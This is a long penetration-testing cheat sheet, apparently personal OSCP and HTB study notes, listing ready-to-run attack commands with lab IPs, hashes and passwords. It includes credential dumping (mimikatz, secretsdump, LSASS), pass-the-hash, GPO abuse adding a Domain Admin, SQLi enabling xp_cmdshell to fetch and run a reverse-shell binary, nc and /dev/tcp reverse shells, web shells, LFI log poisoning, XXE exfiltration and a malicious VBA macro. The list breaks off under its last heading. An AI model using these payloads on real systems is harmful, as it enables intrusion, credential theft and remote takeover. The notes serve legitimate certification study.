**secretsdump remotely with NTLM hash**
	python3 ~/tools/impacket-0.12.0/examples/secretsdump.py "SECURE/Administrator"@"secure.secura.yzx" -hashes ":a51493b0b06e5e35f855245e71af1d14"

**upload mimikatz via evil-winrm**
	upload .././../../../../../../../../../home/kali/tools/windowsstuff/mimikatz.exe

**psexec with NTLM hash (when evil-winrm + mimikatz crashes)**
	python3 ~/tools/impacket-0.12.0/examples/psexec.py "SECURE/Administrator"@"secure.secura.yzx" -hashes ":a51493b0b06e5e35f855245e71af1d14"

**dump logon passwords (mimikatz)**
	sekurlsa::logonpasswords

**nxc LDAP check (domain access)**
	nxc ldap 192.168.149.97 -u user -p 'password'

**bloodhound-python full collection**
	bloodhound-python -c all --dns-tcp --dns-timeout 20 -dc dc01.secura.yzx -u 'user' -p 'password' -d secura.yzx -v -ns 192.168.149.97

**extract domain users from bloodhound JSON**
	cat *users* | jq -r '.data[].Properties.samaccountname' > ../domainusers

**test creds on target (local-auth)**
	nxc smb 192.168.149.96 -u apache -p 'New2Era4.!' --local-auth --shares
	nxc winrm 192.168.149.96 -u apache -p 'New2Era4.!' --local-auth

**evil-winrm with local account**
	evil-winrm -i 192.168.149.96 -u apache -p 'New2Era4.!'

**copy locked .ibd file + download (workaround)**
	copy creds.ibd backup.ibd
	download backup.ibd
	# Convert backup.ibd to SQL at: https://sqlizer.io/

**read locked file as base64 (alt method)**
	$file="C:\xampp\mysql\data\creds\creds.ibd"
	[Convert]::ToBase64String([IO.File]::ReadAllBytes($file))

**validate charlotte creds against DC (LDAP)**
	nxc ldap 192.168.149.97 -u charlotte -p 'Game2On4.!'

**pygpoabuse — add user to Domain Admins via GPO WriteOwner**
	python3 pygpoabuse.py 'secura.yzx/charlotte:Game2On4.!' -gpo-id "31B2F340-016D-11D2-945F-00C04FB984F9" -taskname "Webdev disable" -dc-ip 192.168.149.97 -powershell -command "net group 'Domain Admins' charlotte /add"
	# pyGPOAbuse: https://github.com/Hackndo/pyGPOAbuse

**check winrm access on DC**
	nxc winrm 192.168.149.97 -u charlotte -p 'Game2On4.!'

**evil-winrm on DC as charlotte**
	evil-winrm -i 192.168.149.97 -u charlotte -p 'Game2On4.!'

**verify charlotte in Domain Admins**
	net user charlotte /domain

**secretsdump NTDS.DIT from DC (charlotte creds)**
	python3 ~/tools/impacket-0.12.0/examples/secretsdump.py "secura.yzx/charlotte":'Game2On4.!'@"dc01.secura.yzx"

**evil-winrm DC as admin via PTH**
	evil-winrm -i dc01 -u administrator -H 'd38e7c66048f80fd9566ab85afca76b1'

**proof grab (whoami + hostname + flag)**
	whoami; hostname; ipconfig; type proof.txt

### OSCP AD Lab Workflow

**validate provided creds via NXC**
	nxc smb $dc -u $user -p $pass
	nxc ldap $dc -u $user -p $pass

**check winrm access**
	nxc winrm $target -u $user -p $pass

**check signing (for relay attacks)**
	nxc smb $target --gen-relay-list targets.txt

**enum all AD users (provided creds)**
	impacket-GetADUsers $domain/$user:$pass -dc-ip $dc -all

**kerberoast with domain creds**
	.\Rubeus.exe kerberoast /domain:$domain /dc:$dc /nowrap

**mimikatz logonpasswords**
	mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit

**pivot then secretsdump DC**
	impacket-secretsdump $domain/Administrator@$dc -hashes :<ntlm_hash>

### Web / SQLi / xp\_cmdshell

**dirsearch web enum**
	dirsearch -u http://192.168.207.121/

**enable xp\_cmdshell via SQLi (step 1)**
	admin'';EXEC sp_configure 'xp_cmdshell',1; --

**enable xp\_cmdshell via SQLi (step 2)**
	admin'';EXEC sp_configure reconfigure; --

**test xp\_cmdshell via SQLi**
	admin'';EXEC xp_cmdshell ''cmd'; --

### Reverse Shell Payload

**generate payload (msfvenom)**
	msfvenom -p windows/x64/shell_reverse_tcp lhost=192.168.45.166 lport=80 -f exe -o r80.exe

**download payload via SQLi (certutil)**
	admin'';EXEC xp_cmdshell ''certutil -urlcache -split -f http://192.168.45.166:80/r80.exe c:\windows\temp\r80.exe'; --

**execute payload via SQLi**
	admin'';EXEC xp_cmdshell ''c:\windows\temp\r80.exe'; --

### Privilege Escalation

**PrintSpoofer interactive shell**
	PrintSpoofer64.exe -i -c "cmd.exe"

**dump registry hives (SAM/SECURITY/SYSTEM)**
	reg save HKLM\SAM "c:\pe\sam.save"
	reg save HKLM\SECURITY "c:\pe\security.save"
	reg save HKLM\SYSTEM "c:\pe\system.save"

**allow insecure guest auth (SMB)**
	reg add "HKLM\SYSTEM\CurrentControlSet\Services\LanmanWorkstation\Parameters" /v "AllowInsecureGuestAuth" /t reg_dword /d 00000001 /f
	reg add "HKLM\Software\Policies\Microsoft\Windows\LanmanWorkstation" /v "AllowInsecureGuestAuth" /t reg_dword /d 00000001 /f

### Loot Transfer & Secretsdump

**start SMB server on Kali**
	impacket-smbserver -smb2support share .

**copy hive saves to Kali over SMB**
	copy *.save \\192.168.45.166\share\

**secretsdump from SAM/SYSTEM**
	impacket-secretsdump -system system.save -sam sam.save LOCAL

**secretsdump with admin creds + hash**
	impacket-secretsdump Administrator@192.168.207.121 -hashes

### Add Admin User & Enable RDP

**add local admin user**
	net user hardlims Aa123456 /add
	net localgroup administrators hardlims /add

**enable RDP via registry**
	REG ADD HKLM\SYSTEM\CurrentControlSet\Control\Terminal" "Server /v fDenyTSConnections /t REG_DWORD /d 00000000 /f

**connect via xfreerdp**
	xfreerdp /v:192.168.207.121 /u <USER> /p <PASS> /size:90%

### Port Forwarding & Pivoting

**SSH reverse tunnel for proxychains**
	ssh kali@192.168.45.166 -R 1080

**proxychains4.conf entry**
	# Add to /etc/proxychains4.conf:
	socks5 127.0.0.1 1080

**password spray SMB via proxychains**
	proxychains -q crackmapexec smb ./ip.txt -u joe -p Flowers1

**smbexec via proxychains**
	proxychains -q impacket-smbexec medtech.com/joe@172.16.207.11

**RDP spray via proxychains (hydra)**
	proxychains -q hydra -l yoshi -p 'Mushroom!' -M ip.txt rdp -I

**RDP login via proxychains**
	proxychains xfreerdp /v:172.16.207.12 /u <USER> /p '<PASS>' /d medtech.com /size:90% /drive:.,. /timeout:10000

### Lateral Movement

**smbexec leon on .13**
	proxychains -q impacket-smbexec medtech.com/leon:'rabbit'@172.16.207.13

**smbexec leon on .82**
	proxychains -q impacket-smbexec medtech.com/leon:'rabbit'@172.16.207.82

**smbexec leon on .83**
	proxychains -q impacket-smbexec medtech.com/leon:'rabbit'@172.16.207.83

**smbexec leon on .10 (DC)**
	proxychains -q impacket-smbexec medtech.com/leon:'rabbit'@172.16.207.10

**extract NTLM from file monitor backup**
	copy c:\users\joe\documents\filemonitorbackup.log \\192.168.45.166\share
	cat fileMonitorBackup.log | dos2unix | grep NTLM

**crack NTLM hash**
	hashcat -m 1000 hash2.txt /home/kali/rockyou.txt

### Linux Shell Escape

**python shell escape**
	echo os.system('/bin/bash')

**sudo openvpn privesc**
	sudo openvpn --dev null --script-security 2 --up '/bin/sh -c sh'

**SSH login**
	ssh offsec@192.168.207.120

**SSH key login**
	ssh -i id_rsa mario@172.16.207.14

**hydra SSH brute**
	hydra -l offsec -P /rockyou.txt -t 10 ssh://192.168.207.122

### SNMP & Vesta Recon

**UDP + SNMP nmap scan**
	nmap -A -sV -sC -sU 192.168.212.156 --top-ports 10 -Pn

**snmpwalk NET-SNMP extend objects**
	snmpwalk -v 2c -c public 192.168.212.156 NET-SNMP-EXTEND-MIB::nsExtendObjects

**Vesta exploit (python)**
	python vestaROOT.py https://192.168.212.156:8083 Jack 3PUKsX98BMupBiCf

**exiftool metadata recon**
	exiftool -a NEWSLETTER-TEMPLATE.pdf

### Reverse Shell & PrivEsc

**download nc via wget**
	wget http://192.168.45.233/nc -O /tmp/nc
	chmod +x nc

**nc reverse shell**
	./nc -nv 192.168.45.233 443 -e /bin/bash

**spawn PTY**
	python3 -c 'import pty; pty.spawn("/bin/bash")'

**cron tar wildcard PrivEsc**
	cd /etc/cron.d
	cat 2minutes
	echo "chmod u+s /bin/bash" > test.sh
	echo "" > "--checkpoint-action=exec=sh test.sh"
	echo "" > --checkpoint=1
	/bin/bash -p

### Windows Creds & Lateral Movement

**strings exe for password**
	strings admintool.exe | grep password

**PowerShell history**
	type C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

**evil-winrm via proxychains**
	proxychains evil-winrm -i 10.10.102.154 -u Administrator -p hghgib6vHT3bVWf

**PtH smbexec via proxychains**
	proxychains impacket-smbexec oscp.exam/tom_admin@10.10.102.152 -hashes :4979d69d4ca66955c075c41cf45f24dc

### Service Abuse / DLL Hijack

**check service config**
	sc qc GPGOrchestrator

**download nc via certutil**
	certutil -urlcache -split -f http://192.168.45.233/nc.exe c:\windows\temp\nc.exe

**hijack service binary path**
	sc config GPGOrchestrator binpath= "C:\Windows\Temp\nc.exe -e cmd.exe 192.168.45.233 443"
	net stop GPGOrchestrator
	net start GPGOrchestrator

### Metasploit

**Mobile Mouse RCE (Metasploit)**
	use exploit/windows/misc/mobile_mouse_rce
	set rhosts 192.168.212.155
	set lhost 192.168.45.233
	run

## HTB Academy Cheat Sheets

### Footprinting — Service Enumeration

**FTP: anonymous download all**
	wget -m --no-passive ftp://anonymous:anonymous@<target>

**SMB: null session enum**
	smbclient -N -L //<FQDN/IP>

**SMB: enum4linux full**
	enum4linux-ng.py <FQDN/IP> -A

**NFS: show + mount**
	showmount -e <FQDN/IP>
	mount -t nfs <FQDN/IP>:/<share> ./targetNFS/ -o nolock

**DNS: zone transfer**
	dig axfr <domain.tld> @<nameserver>

**DNS: subdomain brute force**
	dnsenum --dnsserver <nameserver> --enum -p 0 -s 0 -o found_subdomains.txt -f ~/subdomains.list <domain.tld>

**SNMP: walk + OID brute**
	snmpwalk -v2c -c <community string> <FQDN/IP>
	onesixtyone -c community-strings.list <FQDN/IP>

**MSSQL: impacket login**
	mssqlclient.py <user>@<FQDN/IP> -windows-auth

**Certificate transparency**
	curl -s https://crt.sh/\?q\=<targetdomain>\&output\=json | jq .

### File Inclusion — LFI/RFI Payloads

**Basic LFI**
	/index.php?language=/etc/passwd

**LFI with path traversal**
	/index.php?language=../../../../etc/passwd

**LFI bypass double slash**
	/index.php?language=....//....//....//....//etc/passwd

**LFI URL encode bypass**
	/index.php?language=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd

**PHP base64 filter (read source)**
	/index.php?language=php://filter/read=convert.base64-encode/resource=config

**RCE via data wrapper**
	/index.php?language=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8%2BCg%3D%3D&cmd=id

**Log poison — inject PHP User-Agent**
	curl -s "http://<SERVER>" -A '<?php system($_GET["cmd"]); ?>'

**Log RCE after poisoning**
	/index.php?language=/var/log/apache2/access.log&cmd=id

**ffuf LFI fuzz**
	ffuf -w /opt/useful/SecLists/Fuzzing/LFI/LFI-Jhaddix.txt:FUZZ -u 'http://SERVER/index.php?language=FUZZ' -fs 2287

### File Upload Attacks

**Basic PHP web shell**
	<?php system($_REQUEST['cmd']); ?>

**Basic ASP web shell**
	<% eval request('cmd') %>

**Generate PHP reverse shell (msfvenom)**
	msfvenom -p php/reverse_php LHOST=OUR_IP LPORT=OUR_PORT -f raw > reverse.php

**Bypass: uncommon extension**
	shell.phtml

**Bypass: case manipulation**
	shell.pHp

**Bypass: double extension**
	shell.jpg.php

**Bypass: reverse double extension**
	shell.php.jpg

**Bypass: character injection before extension**
	shell%20.php  /  shell%0a.php  /  shell%00.php

### SQL Injection — MySQL Reference

**DB enumeration (current DB)**
	cn' UNION select 1,database(),2,3-- -

**List all databases**
	cn' UNION select 1,schema_name,3,4 from INFORMATION_SCHEMA.SCHEMATA-- -

**List tables in DB**
	cn' UNION select 1,TABLE_NAME,TABLE_SCHEMA,4 from INFORMATION_SCHEMA.TABLES where table_schema='dev'-- -

**List columns in table**
	cn' UNION select 1,COLUMN_NAME,TABLE_NAME,TABLE_SCHEMA from INFORMATION_SCHEMA.COLUMNS where table_name='credentials'-- -

**Dump credentials**
	cn' UNION select 1, username, password, 4 from dev.credentials-- -

**Read local file**
	cn' UNION SELECT 1, LOAD_FILE('/etc/passwd'), 3, 4-- -

**Write webshell via OUTFILE**
	cn' union select '',"<?php system($_REQUEST[0]); ?>", "", "" into outfile '/var/www/html/shell.php'-- -

**Find current user**
	cn' UNION SELECT 1, user(), 3, 4-- -

**Check super privileges**
	cn' UNION SELECT 1, super_priv, 3, 4 FROM mysql.user WHERE user='root'-- -

### Command Injection — Bypass Techniques

**Injection operators (Linux)**
	; id  |id  &&id  ||id  `id`  $(id)

**Space bypass — tabs**
	cat%09/etc/passwd

**Space bypass — IFS**
	cat${IFS}/etc/passwd

**Slash bypass**
	${PATH:0:1}etc${PATH:0:1}passwd

**Case manipulation RCE**
	$(tr "[A-Z]" "[a-z]"<<<"WhOaMi")

**Reversed command**
	$(rev<<<'imaohw')

**Base64 encoded command**
	bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)

**Windows — space bypass CMD**
	%09  or  %PROGRAMFILES:~10,-5%

**Windows — base64 exec (PS)**
	iex "$([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('dwBoAG8AYQBtAGkA')))"

### Password Attacks — HTB Reference

**cewl generate wordlist**
	cewl https://www.target.com -d 4 -m 6 --lowercase -w wordlist.txt

**hashcat rule-based mutation**
	hashcat --force password.list -r custom.rule --stdout > mut_password.list

**netexec SMB shares + SAM**
	netexec smb <ip> --local-auth -u <user> -p <pass> --sam

**LSASS dump (rundll32)**
	rundll32 C:\windows\system32\comsvcs.dll, MiniDump 672 C:\lsass.dmp full

**pypykatz parse LSASS dump**
	pypykatz lsa minidump /path/to/lsassdumpfile

**SAM registry dump**
	reg.exe save hklm\sam C:\sam.save
	reg.exe save hklm\system C:\system.save
	python3 secretsdump.py -sam sam.save -system system.save LOCAL

**crack NTLM (hashcat)**
	hashcat -m 1000 dumpedhashes.txt /usr/share/wordlists/rockyou.txt

**ssh2john + crack**
	python3 ssh2john.py SSH.private > ssh.hash && john ssh.hash --wordlist=rockyou.txt

**Pivoting via SSH SOCKS**
	ssh -D 9050 user@<DMZ01> && sudo proxychains -q nmap -sT -Pn 172.16.119.13 --open

### Linux PrivEsc — HTB Reference

**World-writable dirs/files**
	find / -path /proc -prune -o -type d -perm -o+w 2>/dev/null
	find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null

**SUID binaries (detailed)**
	find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null

**pspy run**
	./pspy64 -pf -i 1000

**LD\_PRELOAD escalation**
	sudo LD_PRELOAD=/tmp/root.so /usr/sbin/apache2 restart

**Perl cap\_setuid**
	perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'

**apt-get changelog escape**
	sudo apt-get changelog apt
	# then type: !/bin/sh

**LXD container escape**
	lxd init
	lxc image import alpine.tar.gz alpine.tar.gz.root --alias alpine
	lxc init alpine r00t -c security.privileged=true
	lxc config device add r00t mydev disk source=/ path=/mnt/root recursive=true
	lxc start r00t
	lxc exec r00t /bin/sh

**NFS mount**
	showmount -e <ip>
	sudo mount -t nfs <ip>:/tmp /mnt

**Lynis audit**
	./lynis audit system

### ffuf Web Fuzzing

**Directory fuzzing**
	ffuf -w /opt/useful/seclists/Discovery/Web-Content/directory-list-2.3-small.txt:FUZZ -u http://SERVER_IP:PORT/FUZZ

**Extension fuzzing**
	ffuf -w /opt/useful/seclists/Discovery/Web-Content/web-extensions.txt:FUZZ -u http://SERVER_IP:PORT/indexFUZZ

**Recursive fuzzing**
	ffuf -w wordlist.txt:FUZZ -u http://SERVER_IP:PORT/FUZZ -recursion -recursion-depth 1 -e .php -v

**Subdomain fuzzing**
	ffuf -w /opt/useful/seclists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ -u https://FUZZ.target.com/

**VHost fuzzing**
	ffuf -w wordlist.txt:FUZZ -u http://target.htb:PORT/ -H 'Host: FUZZ.target.htb' -fs xxx

**Parameter fuzzing GET**
	ffuf -w /opt/useful/seclists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ -u 'http://target/admin.php?FUZZ=key' -fs xxx

**Parameter fuzzing POST**
	ffuf -w wordlist.txt:FUZZ -u http://target/admin.php -X POST -d 'FUZZ=key' -H 'Content-Type: application/x-www-form-urlencoded' -fs xxx

**Value fuzzing POST**
	ffuf -w ids.txt:FUZZ -u http://target/admin.php -X POST -d 'id=FUZZ' -H 'Content-Type: application/x-www-form-urlencoded' -fs xxx

### Web Attacks — XXE / Verb Tampering / IDOR

**Set HTTP method with curl**
	curl -X OPTIONS http://target

**XXE: define entity to file**
	<!ENTITY xxe SYSTEM "file:///etc/passwd">

**XXE: PHP filter base64**
	<!ENTITY company SYSTEM "php://filter/convert.base64-encode/resource=index.php">

**XXE: OOB exfiltration**
	<!ENTITY % oob "<!ENTITY content SYSTEM 'http://OUR_IP:8000/?content=%file;'>">

**MD5 hash a string**
	echo -n 'value' | md5sum

**Base64 encode**
	echo -n 'value' | base64

## Commands I Studied

### DNS Enumeration

**Install gobuster**
	sudo apt update && sudo apt install gobuster

**gobuster DNS brute-force with LLM wordlist**
	gobuster dns -d megacorpone.com -w wordlist.txt -t 10

**gobuster dir enumeration (Module 8)**
	gobuster dir -u 192.168.50.20 -w /usr/share/wordlists/dirb/common.txt -t 5

### Web App Assessment Tools

**nmap web fingerprint**
	nmap -p 80,443 --script http-methods,http-title,http-headers $target

**gobuster dir scan**
	gobuster dir -u http://$target -w /usr/share/wordlists/dirb/common.txt -t 30

**check response headers (curl)**
	curl -I http://$target

**inspect sitemap.xml**
	curl http://$target/sitemap.xml

**check robots.txt**
	curl http://$target/robots.txt

**gobuster API enumeration**
	gobuster dir -u http://$target -w /usr/share/wordlists/dirb/big.txt -p pattern.txt

### Directory Traversal & LFI/RFI

**basic directory traversal test**
	curl http://$target/index.php?page=../../../../../../../../../etc/passwd

**steal SSH private key via traversal**
	curl http://$target/index.php?page=../../../../../../../../../home/offsec/.ssh/id_rsa

**LFI – read Apache access.log**
	curl http://$target/index.php?page=../../../../../../../../../var/log/apache2/access.log

**LFI log poisoning – inject PHP in User-Agent**
	# In Burp/curl: set User-Agent to: <?php echo system($_GET['cmd']); ?>
	curl -A '<?php echo system($_GET["cmd"]); ?>' http://$target/index.php

**LFI RCE via log poison + cmd**
	curl http://$target/index.php?page=../../../../../../../../../var/log/apache2/access.log&cmd=id

**PHP filter wrapper – read source b64**
	curl 'http://$target/index.php?page=php://filter/convert.base64-encode/resource=admin.php'

**decode PHP filter output**
	echo 'BASE64STRING' | base64 -d

**data:// wrapper RCE (URL encoded)**
	curl "http://$target/index.php?page=data://text/plain,<?php%20echo%20system('ls');?>"

**data:// wrapper with base64 encode**
	echo -n '<?php echo system($_GET["cmd"]);?>' | base64
	curl "http://$target/index.php?page=data://text/plain;base64,PD9waHAgZWNobyBzeXN0ZW0oJF9HRVRbImNtZCJdKTs/Pg==&cmd=ls"

**bash reverse shell via LFI**
	bash -c 'bash -i >& /dev/tcp/$kali/4444 0>&1'

**RFI test**
	curl 'http://$target/index.php?page=http://$kali/shell.php'

**OS command injection – semicolon**
	curl -X POST --data 'Archive=git%3Bipconfig' http://$target:8000/archive

**OS command injection – PowerShell detection**
	curl -X POST --data 'Archive=git%3B(dir%202%3E%261%20*%60%7Cecho%20CMD)%3B%26%3C%23%20rem%20%23%3Eecho%20PowerShell' http://$target:8000/archive

**Powercat reverse shell via cmd injection**
	cp /usr/share/powershell-empire/empire/server/data/module_source/management/powercat.ps1 .
	python3 -m http.server 80
	# victim: IEX(New-Object Net.WebClient).DownloadString('http://$kali/powercat.ps1'); powercat -c $kali -p 4444 -e powershell

### SQL Injection

**SQLi auth bypass**
	offsec' OR 1=1 -- //

**SQLi error-based version**
	' or 1=1 in (select @@version) -- //

**SQLi error-based single column dump**
	' or 1=1 in (SELECT password FROM users WHERE username = 'admin') -- //

**SQLi UNION column count (ORDER BY)**
	' ORDER BY 1-- //
	' ORDER BY 5-- //  # increase until error

**SQLi UNION fingerprint DB**
	' UNION SELECT null, null, database(), user(), @@version -- //

**SQLi UNION dump tables/columns**
	' union select null, table_name, column_name, table_schema, null from information_schema.columns where table_schema=database() -- //

**SQLi UNION dump users table**
	' UNION SELECT null, username, password, description, null FROM users -- //

**SQLi MySQL write webshell (INTO OUTFILE)**
	' UNION SELECT "<?php system($_GET['cmd']);?>", null, null, null, null INTO OUTFILE "/var/www/html/tmp/webshell.php" -- //

**MSSQL enable xp\_cmdshell**
	EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;

**MSSQL xp\_cmdshell execute**
	EXECUTE xp_cmdshell 'whoami';

### Client-Side Attacks

**setup WebDAV server (WsgiDAV)**
	pip3 install wsgidav
	mkdir /home/kali/webdav && touch /home/kali/webdav/test.txt
	/home/kali/.local/bin/wsgidav --host=0.0.0.0 --port=80 --auth=anonymous --root /home/kali/webdav/

**connect to Windows client (xfreerdp)**
	xfreerdp /u:stephanie /d:corp.com /v:$target

**VBA macro – Word AutoOpen reverse shell base**
	Sub AutoOpen()
	  MyMacro
	End Sub
	Sub Document_Open()
	  MyMacro
	End Sub
	Sub MyMacro()
	  CreateObject("Wscript.Shell").Run "powershell"
	End Sub

**encode PowerShell command for VBA macro**
	python3 -c "import base64; payload='IEX(New-Object Net.WebClient).DownloadString(\"http://$kali/powercat.ps1\"); powercat -c $kali -p 4444 -e powershell'; encoded=base64.b64encode(payload.encode('utf-16le')).decode(); print(encoded)"

**Windows Library file (.Library-ms) XML template**
	# Create config.Library-ms with content:
	<?xml version="1.0" encoding="UTF-8"?>
	<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
	<name>@windows.storage.dll,-34582</name>
	<version>6</version>
	<isLibraryPinned>true</isLibraryPinned>
	<iconReference>imageres.dll,-1003</iconReference>
	<templateInfo>
	<folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
	</templateInfo>
	<searchConnectorDescriptionList>
	<searchConnectorDescription>
	<isDefaultSaveLocation>true</isDefaultSaveLocation>
	<isSupported>false</isSupported>
	<simpleLocation>
	<url>http://$kali</url>
	</simpleLocation>
	</searchConnectorDescription>
	</searchConnectorDescriptionList>
	</libraryDescription>

### Locating Public Exploits

**update exploitdb**
	sudo apt update && sudo apt install exploitdb

**searchsploit basic search**
	searchsploit remote smb microsoft windows

**searchsploit copy exploit to cwd**
	searchsploit -m windows/remote/48537.py
	searchsploit -m 42031

**searchsploit EDB-ID path**
	searchsploit -p 39446

**searchsploit strict version**
	searchsploit -s Apache Struts 2.0.0

**nmap NSE scripts list for service**
	ls /usr/share/nmap/scripts/ | grep smb
	nmap --script smb-vuln-ms17-010 -p 445 $target

### Password Attacks

**check domain account lockout policy**
	net accounts

**uncompress rockyou.txt**
	sudo gzip -d /usr/share/wordlists/rockyou.txt.gz

**hydra SSH dictionary attack**
	hydra -l george -P /usr/share/wordlists/rockyou.txt -s 2222 ssh://192.168.50.201

**hydra RDP password spray**
	hydra -L /usr/share/wordlists/dirb/others/names.txt -p 'SuperS3cure1337#' rdp://192.168.50.202

**hydra HTTP POST login form**
	hydra -l admin -P /usr/share/wordlists/rockyou.txt $target http-post-form '/login.php:user=^USER^&pass=^PASS^:Invalid'

**hashcat rule mutation (append 1, capitalize, !)**
	echo '$1 c $!' > demo.rule && hashcat -r demo.rule --stdout demo.txt

**hashcat crack MD5 with rule**
	hashcat -m 0 crackme.txt /usr/share/wordlists/rockyou.txt -r demo3.rule --force

**hashcat crack NTLM (mode 1000)**
	hashcat -m 1000 hashes.ntlm /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force

**mimikatz – dump NTLM from SAM**
	mimikatz # privilege::debug
	mimikatz # token::elevate
	mimikatz # lsadump::sam

**mimikatz – logon passwords**
	mimikatz # sekurlsa::logonpasswords

**smbclient PtH**
	smbclient \\\\$target\\secrets -U Administrator --pw-nt-hash 7a38310ea6f0027ee955abed1762964b

**impacket-psexec PtH**
	impacket-psexec -hashes 00000000000000000000000000000000:7a38310ea6f0027ee955abed1762964b Administrator@$target

**impacket-wmiexec PtH**
	impacket-wmiexec -hashes :NTLM_HASH Administrator@$target

**start Responder for NTLMv2 capture**
	sudo responder -I tap0 -v

**capture NTLMv2 hash (dir command on victim)**
	dir \\\\$kali\\test  # run on victim to trigger authentication

**hashcat crack NTLMv2 (mode 5600)**
	hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt --force

### Windows Privilege Escalation

**situational awareness – user & groups**
	whoami && whoami /priv && whoami /groups

**list local users (PowerShell)**
	Get-LocalUser

**list local groups**
	Get-LocalGroup

**members of Administrators group**
	Get-LocalGroupMember Administrators

**OS version + architecture**
	systeminfo
	cmdkey /list

**running services with binary paths**
	Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'}

**find sensitive files (XAMPP, text docs)**
	Get-ChildItem -Path C:\xampp -Include *.txt,*.ini -File -Recurse -ErrorAction SilentlyContinue
	Get-ChildItem -Path C:\Users\$user -Include *.txt,*.pdf,*.xls,*.doc -File -Recurse -ErrorAction SilentlyContinue

**find KeePass database**
	Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue

**icacls – check file permissions**
	icacls 'C:\Program Files\Enterprise Apps'

**service binary hijack – replace binary**
	# 1. Compile adduser.c (adds admin user)
	x86_64-w64-mingw32-gcc adduser.c -o adduser.exe
	# 2. Download to target
	iwr -uri http://$kali/adduser.exe -Outfile 'C:\xampp\mysql\bin\mysqld.exe'
	# 3. Reboot
	shutdown /r /t 0

**find unquoted service paths**
	wmic service get name,pathname | findstr /i /v "C:\Windows\\" | findstr /i /v """"

**check scheduled tasks**
	schtasks /query /fo LIST /v | findstr /i 'taskname\|task to run\|run as user'

**icacls on scheduled task binary**
	icacls C:\Users\steve\Pictures\BackendCacheCleanup.exe

**Windows Exploit – check SeImpersonate**
	whoami /priv | findstr SeImpersonate

**WinPEAS automated enum**
	.\winpeas.exe quiet

### Linux Privilege Escalation

**manual enum – id, hostname, OS**
	id && hostname && cat /etc/issue && uname -a

**enumerate users from /etc/passwd**
	cat /etc/passwd | grep -v nologin | grep -v false

**list running processes**
	ps aux | grep -v '\['

**network connections**
	ss -lntp && netstat -antulp 2>/dev/null

**find installed packages (Debian)**
	dpkg -l | grep -i 'apache\|nginx\|php\|mysql'

**inspect environment variables**
	env | grep -i 'pass\|secret\|key\|cred'

**inspect .bashrc for credentials**
	cat ~/.bashrc && cat /home/*/.bashrc 2>/dev/null

**inspect service footprints (tcpdump)**
	sudo tcpdump -i lo -A -s 65535 | grep -i 'pass\|user'

**cron log check**
	grep 'CRON' /var/log/syslog | tail -20

**find writable cron scripts**
	cat /etc/crontab && ls -la /etc/cron.d/
	find /etc/cron* -writable 2>/dev/null

**abuse cron job – append reverse shell**
	echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc $kali 1234 >/tmp/f' >> /path/to/cron_script.sh

**SUID binaries**
	find / -perm -4000 -type f 2>/dev/null

**SUID find exploit**
	find /home/joe/Desktop -exec "/usr/bin/bash" -p \;

**Linux capabilities enum**
	/usr/sbin/getcap -r / 2>/dev/null

**exploit perl cap\_setuid**
	perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'

**sudo -l and abuse apt-get**
	sudo -l
	# if apt-get allowed:
	sudo apt-get changelog apt
	# then type: !/bin/sh

**linpeas automated enum**
	wget http://$kali/linpeas.sh -O /tmp/lp.sh && chmod +x /tmp/lp.sh && ./tmp/lp.sh | tee /tmp/lp_out.txt

**crunch custom wordlist**
	crunch 6 6 -t Lab%%% > wordlist.txt

### AD Enumeration

**net user /domain**
	net user /domain

**net group /domain**
	net group /domain

**net user (specific user)**
	net user jeffadmin /domain

**net group (members)**
	net group 'Sales Department' /domain

**PowerView import**
	Import-Module .\PowerView.ps1

**PowerView – domain info**
	Get-NetDomain

**PowerView – all users**
	Get-NetUser | select cn,pwdlastset,lastlogon

**PowerView – all groups**
	Get-NetGroup | select cn

**PowerView – group members**
	Get-NetGroup 'Sales Department' | select member

**PowerView – find SPN accounts**
	Get-NetUser -SPN | select samaccountname,serviceprincipalname

**PowerView – users w/o preauth (AS-REP target)**
	Get-DomainUser -PreauthNotRequired | select samaccountname

**SharpHound data collection**
	.\SharpHound.exe -c All --outputdirectory C:\temp\

**BloodHound – start neo4j + bloodhound**
	sudo neo4j start && bloodhound

**kerbrute user enum**
	kerbrute userenum --dc $dc -d $domain /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt

### Attacking AD Authentication

**net accounts (check lockout threshold)**
	net accounts

**AD password spray via LDAP (PowerShell)**
	.\Spray-Passwords.ps1 -Pass Nexus123! -Admin

**crackmapexec SMB password spray**
	crackmapexec smb $target -u users.txt -p 'Nexus123!' -d $domain --continue-on-success

**crackmapexec check admin (Pwn3d!)**
	crackmapexec smb $target -u $user -p 'Flowers1' -d $domain

**AS-REP Roast (impacket)**
	impacket-GetNPUsers -dc-ip $dc -request -outputfile hashes.asreproast $domain/$user

**hashcat crack AS-REP hash (mode 18200)**
	sudo hashcat -m 18200 hashes.asreproast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force

**Rubeus AS-REP roast**
	.\Rubeus.exe asreproast /nowrap

**Kerberoast (Rubeus)**
	.\Rubeus.exe kerberoast /outfile:hashes.kerberoast /nowrap

**hashcat crack TGS-REP hash (mode 13100)**
